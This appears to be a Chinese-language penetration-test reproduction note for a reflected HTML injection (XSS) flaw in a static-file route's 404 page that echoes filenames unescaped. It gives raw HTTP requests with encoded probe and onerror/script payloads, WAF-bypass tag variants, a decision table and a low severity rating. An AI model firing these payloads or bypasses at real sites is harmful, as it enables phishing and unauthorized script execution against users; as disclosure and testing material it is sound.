# 静态文件路由 404 处理器未转义文件名 → 反射型 HTML 注入

## 前置条件
- 目标有公开静态文件路由，形如 `GET /files/<filename>`（同类：`/uploads/`、`/media/`、`/static/`）
- 文件不存在时由**应用自己**渲染错误页（不是 nginx/OSS 的默认 404），且 body 里回显请求到的文件名
- 无需认证、无需 Cookie

## 复现三步

### 1) 基线：确认 404 且回显文件名
```
GET /files/0000000000_nonexistent.png HTTP/1.1
Host: <TARGET>
User-Agent: <UA>
```
期望：
```
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=utf-8

File: 0000000000_nonexistent.png not found
```

### 2) 标签探测：看是否做 HTML 转义（`<` 必须 percent-encode）
```
GET /files/0000000000_%3Cb%3Exm4rk%3C%2Fb%3E.png HTTP/1.1
Host: <TARGET>
User-Agent: <UA>
```
实测回显（逐字）：
```
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=utf-8
Content-Length: 43

File: 0000000000_<b>xm4rk</b>.png not found
```
标签原样出现 ⇒ 输出未编码，HTML 注入成立。

### 3) 可执行载荷：浏览器打开即执行
```
GET /files/0000000000_%3Cimg%20src%3Dx%20onerror%3Ddocument.title%3D%27PROBE%27%3E.png HTTP/1.1
Host: <TARGET>
User-Agent: <UA>
```
回显：
```
File: 0000000000_<img src=x onerror=document.title='PROBE'>.png not found
```
真实浏览器打开该 URL，标题被改写 = 同源 JS 执行确认。等价载荷：`%3Cscript%3Edocument.title%3D%27PROBE%27%3C%2Fscript%3E`。

## 判据表
| 观测 | 结论 |
|---|---|
| 404 + `Content-Type: text/html` + body 含未转义 `<` / `>` | 反射型 HTML 注入成立 |
| body 里是 `&lt;` / `&#60;` | 已编码，丢弃 |
| `Content-Type: text/plain` 或 JSON | 浏览器不解析，实际不可利用 |
| 404 但 body 不含文件名 | 无反射 |
| 回显的是 nginx / OSS 默认页 | 打的是代理层，不是应用 |

## 常见失败原因
- **二次编码**：写成 `%253C`，后端解出字面量 `%3C`，看着像没转义其实是没注入
- **WAF 拦 `<` `>` `onerror`**：换等价标签（`%3Csvg%2Fonload%3D`、`%3Cbody%20onpageshow%3D`）先确认拦截点
- **反向代理自定义 error_page**：回显来自代理而非应用，标签可能被代理转义
- **静态层直接命中对象存储**：返回 XML 错误（`<Error><Code>NoSuchKey`），没有反射面
- **路径归一化**：`../`、`%2F` 被吃掉导致文件名被截断；用「数字前缀_载荷.png」保持文件名形状

## 影响面与定级
- 只能在静态文件所在 origin 执行 JS。若该 origin 不持有会话（无 Cookie，管理端 token 存在另一源的 sessionStorage/localStorage），**跨源读不到**，不能直接接管管理员会话。
- 真实用途：以该 origin 身份投放钓鱼页 / 发起同源请求 / 绕过「只信任该域」的下游校验。
- 定级 low：需受害者点击特制 URL，且不直接换取凭据。

## 实测记录
2026-11-10 07:27 UTC，curl 直连实测，原始请求/响应落盘（`.hdr` / `.body`）。浏览器侧 JS 执行未复核，仅确证服务端未转义反射。
